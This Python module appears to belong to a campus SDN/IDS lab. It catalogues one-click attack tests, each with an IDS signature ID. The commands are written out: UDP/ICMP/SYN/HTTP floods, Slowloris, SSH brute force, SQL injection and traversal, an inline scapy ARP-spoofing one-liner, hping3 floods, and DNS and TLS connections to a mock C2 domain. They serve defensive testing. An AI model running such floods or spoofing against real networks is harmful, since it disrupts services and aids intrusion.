"""Catalogo de las pruebas del plan (15 de R5 y 7 de R4) que el War Room puede lanzar con un clic.

Cada prueba reproduce el comando usado en el plan de pruebas, desde la misma VM. Los comandos son fijos: el navegador
solo manda la clave de la prueba, nunca texto que termine en una VM.

Un paso es (vm, comando) mas opciones:
  raiz      se ejecuta con sudo
  fondo     se deja corriendo (servidor de apoyo o detector) y se sigue al paso siguiente tras `espera` segundos
  paralelo  corre a la vez que los pasos contiguos marcados igual
  patron    lo que STOP pasa a pkill -f en esa VM
"""

import re

DIR_REMOTO = "/tmp/r5pruebas"           # aqui se copian los scripts antes de lanzar
REPO_SENSOR = "/home/ubuntu/proyecto-sdn"

# IP de datos de cada origen: si ya esta bloqueada, la prueba no se lanza (primero hay que recuperar el laboratorio)
IP_DATOS = {"h1-profesor": "10.0.1.100", "h2-alumno": "10.0.2.100", "vm-atacante": "203.0.113.103", "server": "10.0.0.10"}
# equipos con sesion 802.1X: al bloquearlos hay que quitar la regla por MAC y volver a autenticar
INTERNOS = {"h1-profesor": "fa:16:3e:b6:96:08", "h2-alumno": "fa:16:3e:71:08:66"}


def _paso(vm, cmd, patron, raiz=False, fondo=False, paralelo=False, espera=0):
    return {"vm": vm, "cmd": cmd, "patron": patron, "raiz": raiz, "fondo": fondo, "paralelo": paralelo, "espera": espera}


def _script(vm, linea, **kw):
    """Un script de pruebas_attacks ejecutado en `vm` desde DIR_REMOTO."""
    return _paso(vm, f"cd {DIR_REMOTO} && timeout 90 python3 -u {linea}", linea.split()[0], **kw)


def _prueba(req, n, nombre, firma, sid, que, pasos, archivos=(), esperado="bloqueo", aviso=""):
    return {"clave": f"{req.lower()}-{n:02d}", "req": req, "n": n, "nombre": nombre, "firma": firma, "sid": sid,
            "que": que, "pasos": pasos, "archivos": ["_comun.py", *archivos] if archivos else [],
            "esperado": esperado, "aviso": aviso}


_ARP = ('python3 -c "from scapy.all import ARP,Ether,sendp,get_if_hwaddr; m=get_if_hwaddr(\'ens4\'); '
        'sendp(Ether(src=m,dst=\'ff:ff:ff:ff:ff:ff\')/ARP(op=2,psrc=\'10.0.1.254\',pdst=\'10.0.1.100\',hwsrc=m),'
        'iface=\'ens4\',count=20,inter=0.5); print(\'10.0.1.254 anunciado desde\', m)"')
_DNS = ('python3 -c \'import socket; q=b"\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00"'
        '+b"".join(bytes([len(p)])+p.encode() for p in "c2-demo.ejemplo-lab.test".split("."))'
        '+b"\\x00\\x00\\x01\\x00\\x01"; socket.socket(socket.AF_INET,socket.SOCK_DGRAM).sendto(q,("203.0.113.103",53)); '
        'print("consulta DNS enviada")\'')
_LISTENER_TLS = ('timeout 25 python3 -c \'import socket,time; s=socket.socket(); '
                 's.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1); s.bind(("0.0.0.0",8443)); s.listen(); '
                 'c,a=s.accept(); print("conexion de",a); c.recv(2048); time.sleep(2)\'')
_NORMAL = ('for i in $(seq 1 10); do curl -s -o /dev/null -m 5 -w "peticion $i: %{http_code}\\n" '
           'http://10.0.0.40:8001/; sleep 1; done')

_LISTA = [
    # ------------------------------------------------------------------ R5: trafico externo y salidas maliciosas
    _prueba("R5", 1, "UDP Flood", "UDP Flood (perimetral)", 9000005, "200 paquetes UDP al servicio desde el exterior.",
            [_script("vm-atacante", "udp_flood.py --destino 10.0.0.40 --puerto 8001 --count 200 --pps 100", raiz=True)],
            ["udp_flood.py"]),
    _prueba("R5", 2, "ICMP Flood", "ICMP Flood (perimetral)", 9000004, "250 pings a 100 por segundo.",
            [_script("vm-atacante", "icmp_flood.py --destino 10.0.0.10 --count 250 --pps 100", raiz=True)],
            ["icmp_flood.py"]),
    _prueba("R5", 3, "ARP Spoofing", "ARP Spoofing", 9000006, "h1 se anuncia como el gateway; un detector en node-sec-1 lo ve.",
            [_paso("node-sec-1", f"cd {REPO_SENSOR} && ONOS_URL=http://192.168.201.2:8181/onos/v1 "
                   "ARP_CONFIABLES=10.0.1.254=02:00:5e:00:00:fe timeout 30 python3 -u "
                   "apps/ids/herramientas/detectar_arp_spoofing.py", "detectar_arp_spoofing", raiz=True, fondo=True, espera=4),
             _paso("h1-profesor", _ARP, "scapy", raiz=True, espera=8)]),
    _prueba("R5", 4, "TCP SYN Flood", "SYN", 9000030, "250 SYN al servicio.",
            [_script("vm-atacante", "syn_flood.py --destino 10.0.0.40 --puerto 8001 --modo flood --count 250 --pps 100",
                     raiz=True)], ["syn_flood.py"]),
    _prueba("R5", 5, "SSH Brute Force", "SSH Brute Force", 9000060, "15 conexiones seguidas, sin autenticar.",
            [_script("vm-atacante", "ssh_brute_force.py --destino 10.0.0.10 --puerto 2222")], ["ssh_brute_force.py"]),
    _prueba("R5", 6, "HTTP Reconnaissance", "HTTP Reconnaissance", 9000061, "Pide rutas tipicas de escaneo.",
            [_script("vm-atacante", "http_reconocimiento.py --destino 10.0.0.40 --puerto 8001 --modo rutas")],
            ["http_reconocimiento.py"]),
    _prueba("R5", 7, "Directory Traversal", "Directory Traversal", 9000063, "Un GET con ../ en la ruta.",
            [_script("vm-atacante", "directory_traversal.py --destino 10.0.0.40 --puerto 8001")], ["directory_traversal.py"]),
    _prueba("R5", 8, "HTTP Exploit (SQLi)", "HTTP Exploit Attempts", 9000064, "Una inyeccion SQL en la URL.",
            [_script("vm-atacante", "http_exploit_attempts.py --destino 10.0.0.40 --puerto 8001 --modo sqli")],
            ["http_exploit_attempts.py"]),
    _prueba("R5", 9, "Slowloris", "Slowloris", 9000066, "25 conexiones que nunca terminan la peticion.",
            [_script("vm-atacante", "slowloris.py --destino 10.0.0.40 --puerto 8001 --conexiones 25 --duracion 20")],
            ["slowloris.py"]),
    _prueba("R5", 10, "HTTP GET Flood", "HTTP GET Flood", 9000067, "150 peticiones GET a 30 por segundo.",
            [_script("vm-atacante", "http_flood.py --destino 10.0.0.40 --puerto 8001 --modo get --count 150 --pps 30")],
            ["http_flood.py"]),
    _prueba("R5", 11, "Archivo EICAR", "EICAR", 9000052, "El server descarga el archivo de prueba de antivirus.",
            [_paso("vm-atacante", f"cd {DIR_REMOTO} && timeout 25 python3 -u eicar_server.py --puerto 8099",
                   "eicar_server.py", fondo=True, espera=3),
             _paso("server", 'curl -s -m 5 http://203.0.113.103:8099/ -o /dev/null -w "respuesta %{http_code}\\n"', "curl")],
            ["eicar_server.py"], aviso="Bloquea el destino: requiere la lista negra de destinos en los sensores."),
    _prueba("R5", 12, "DNS a dominio C2", "Consulta DNS a dominio C2", 9000051, "El server consulta un dominio malicioso.",
            [_paso("server", _DNS, "c2-demo")], aviso="Bloquea el destino: requiere la lista negra de destinos."),
    _prueba("R5", 13, "TLS a dominio C2 (SNI)", "TLS a dominio C2", 9000050, "El server abre TLS hacia el dominio malicioso.",
            [_paso("vm-atacante", _LISTENER_TLS, "c.recv", fondo=True, espera=3),
             _paso("server", "echo | timeout 5 openssl s_client -connect 203.0.113.103:8443 "
                   "-servername c2-demo.ejemplo-lab.test 2>&1 | head -3", "s_client")],
            aviso="Bloquea el destino: requiere la lista negra de destinos."),
    _prueba("R5", 14, "Lista negra de IPs", "lista negra", 9000053, "El server hace ping a una IP maliciosa conocida.",
            [_paso("server", "ping -c 5 -W 1 203.0.113.60", "ping")],
            aviso="Requiere la lista negra de destinos en los sensores."),
    _prueba("R5", 15, "Limite de reglas (TCAM)", "lista negra", 9000053, "Dos IP maliciosas seguidas con cupo de una regla.",
            [_paso("server", "ping -c 3 -W 1 203.0.113.60; sleep 3; ping -c 3 -W 1 203.0.113.61", "ping")],
            aviso="Antes hay que poner MAX_BLOQUEOS=1 en los sensores (a mano) y quitarlo despues."),
    # ------------------------------------------------------------------ R4: ataques desde dentro del campus
    _prueba("R4", 1, "SYN Flood interno", "SYN", 9000030, "h2 inunda un servicio que su rol si permite.",
            [_paso("h2-alumno", "timeout 5 hping3 -S -q -i u2500 -p 8001 10.0.0.40", "hping3", raiz=True)]),
    _prueba("R4", 2, "HTTP GET Flood", "HTTP GET Flood", 9000067, "Peticiones web validas en gran cantidad.",
            [_script("h2-alumno", "http_flood.py --destino 10.0.0.40 --puerto 8001 --modo get --pps 30")], ["http_flood.py"]),
    _prueba("R4", 3, "HTTP POST Flood", "HTTP POST Flood", 9000068, "Peticiones que envian datos.",
            [_script("h2-alumno", "http_flood.py --destino 10.0.0.40 --puerto 8001 --modo post --pps 30")], ["http_flood.py"]),
    _prueba("R4", 4, "Slowloris", "Slowloris", 9000066, "Ataque lento que retiene conexiones.",
            [_script("h2-alumno", "slowloris.py --destino 10.0.0.40 --puerto 8001 --conexiones 25 --duracion 20")],
            ["slowloris.py"]),
    _prueba("R4", 5, "DDoS desde dos equipos", "DDoS SYN distribuido", 9000030, "h1 y h2 a 25 por segundo cada uno.",
            [_paso("h1-profesor", "timeout 10 hping3 -S -q -i u40000 -p 8001 10.0.0.40", "hping3", raiz=True, paralelo=True),
             _paso("h2-alumno", "timeout 10 hping3 -S -q -i u40000 -p 8001 10.0.0.40", "hping3", raiz=True, paralelo=True)]),
    _prueba("R4", 6, "Flood ICMP y UDP interno", "", None, "El rol Alumno no permite ICMP ni UDP: lo corta el switch.",
            [_paso("h2-alumno", "timeout 5 hping3 --icmp -q -i u20000 10.0.0.40; "
                   "timeout 5 hping3 --udp -q -i u20000 -p 8001 10.0.0.40; true", "hping3", raiz=True)],
            esperado="sin_bloqueo"),
    _prueba("R4", 7, "Trafico normal", "", None, "10 peticiones normales: nadie debe ser bloqueado.",
            [_paso("h2-alumno", _NORMAL, "curl")], esperado="sin_bloqueo"),
]

PRUEBAS = {p["clave"]: p for p in _LISTA}


def origenes(prueba):
    """VM que generan trafico en la prueba (sin contar detectores en los sensores)."""
    vistos = []
    for p in prueba["pasos"]:
        if p["vm"] in IP_DATOS and not p["fondo"] and p["vm"] not in vistos:
            vistos.append(p["vm"])
    return vistos


def ips_afectadas(prueba):
    """IP que, si ya estan bloqueadas, harian que la prueba no muestre nada: origenes y destinos maliciosos."""
    ips = {IP_DATOS[vm] for vm in origenes(prueba) if vm != "server"}
    for paso in prueba["pasos"]:
        ips.update(re.findall(r"203\.0\.113\.\d+", paso["cmd"]))
    return ips


def catalogo():
    """Lo que la UI necesita para pintar las listas."""
    return [{"clave": p["clave"], "req": p["req"], "n": p["n"], "nombre": p["nombre"], "firma": p["firma"],
             "sid": p["sid"], "que": p["que"], "esperado": p["esperado"], "aviso": p["aviso"], "origenes": origenes(p),
             "comandos": [{"vm": s["vm"], "cmd": s["cmd"]} for s in p["pasos"]]} for p in _LISTA]
